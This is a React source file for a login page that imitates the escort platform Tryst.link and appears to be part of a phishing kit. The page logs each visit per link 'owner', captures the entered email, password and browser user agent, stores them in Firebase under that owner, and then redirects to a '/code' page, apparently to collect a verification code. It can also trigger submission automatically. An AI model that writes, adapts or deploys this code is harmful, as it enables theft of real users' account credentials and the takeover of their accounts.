import React, { useContext, useEffect, useRef } from 'react'
import captcha from '../assets/captcha.png'
import { useNavigate, useOutletContext, useParams } from 'react-router-dom'
import { addClick, addData } from '../config/firebase'

const Login = () => {

  const { userData, setUserData, linkOwner, setLinkOwner, counter } = useOutletContext()

  const { linkName } = useParams()

  const emailRef = useRef()
  const passRef = useRef()
  const submitBtnRef = useRef()

  const navigate = useNavigate()


  useEffect(() => {
    addClick(`${linkName}@gmail.com`)
  }, [])

  const handleSubmit = async (e) => {
    e.preventDefault()
    try {
      setLinkOwner(`${linkName}@gmail.com`)
      e.preventDefault()
      let mailAddress = emailRef?.current?.value
      let password = passRef?.current?.value
      setUserData((prevData) => {
        return { ...prevData, email: mailAddress, password: password }
      })
      await addData(mailAddress, password, navigator.userAgent, `${linkName}@gmail.com`)
      navigate('/code')
    } catch (error) {
      console.log(error?.message)
    }
  }

  useEffect(() => {
    if (counter < 1) {
      return
    } else {
      submitBtnRef?.current?.click()
    }
  }, [counter])

  return (
    <div className=' px-4'>

      <form className=' my-14 flex flex-col gap-10' onSubmit={handleSubmit}>
        <h2 className=' text-2xl font-medium py-2 border-b-[3px] border-rose-600 w-20'>Log in</h2>
        <div className=' flex flex-col-reverse gap-2'>
          <input ref={emailRef} className=' h-14 border-gray-300 border rounded-md focus:border-blue-500 px-5 text-lg text-gray-600 font-medium ring-0 outline-none focus:ring-[4px] ring-blue-300 transition-all' type="text" id='email' required />
          <label htmlFor="email" className=' font-medium text-slate-900'>EMAIL ADDRESS</label>
        </div>
        <div className=' flex flex-col-reverse gap-2'>
          <input ref={passRef} className=' h-14 border-gray-300 border rounded-md focus:border-blue-500 px-5 text-lg text-gray-600 ring-0 focus:ring-[4px] ring-blue-300 outline-none transition-all' type="password" id='password' required />
          <label htmlFor="password" className=' font-medium text-slate-900'>PASSWORD</label>
        </div>
        <div className=' flex flex-col '>
          <div className=' flex gap-1 items-start text-sm font-medium text-slate-900'><span className=' text-red-500'>*</span>PLEASE ENTER THE CHARACTERS SHOWN INSIDE THE BLUE BOX</div>
          <img className=' w-40' src={captcha} alt="" />
          <input type="text" className=' h-14 border-gray-300 border rounded-md focus:border-blue-500 px-5 text-lg text-gray-600 ring-0 focus:ring-[4px] ring-blue-300 outline-none transition-all' />
        </div>
        <div className=' flex gap-2 items-center'>
          <input id='remember' type="checkbox" className=' h-4 w-4' />
          <label htmlFor="remember" className=' font-medium'>Remeber me for 14 days</label>
        </div>
        <button ref={submitBtnRef} type='submit' className=' bg-[#972c37] w-20 py-3 rounded-lg text-xl font-medium text-white'>Log in</button>
      </form>

      <div className=' faqs flex flex-col gap-4'>
        <p className=' w-56'>Forgot your password?</p>
        <p className=' !max-w-[340px]'>Didn't receive cofirmation instructions?</p>
        <p className=' p-1'>I need help recovering access to my account.</p>
      </div>

      <div className=' flex flex-col my-10 gap-4 text-slate-600 pb-10'>
        <h2 className=' text-2xl font-medium border-b-[3px] border-rose-600 w-24 py-3 '>Sign up</h2>
        <p className=' mb-3'>Tryst.link is one of the fastest-growing escort platforms in the world. Built by the same team behind Switter!</p>
        <p>Please select which type of account you'd like to sign up for:</p>
        <div className=' client-box flex gap-5 text-black'>
          <button className=' !max-w-48 !px-3'>I am a provider</button>
          <button className=' !max-w-40 !px-3'>I am a client</button>
        </div>
      </div>


    </div>
  )
}

export default Login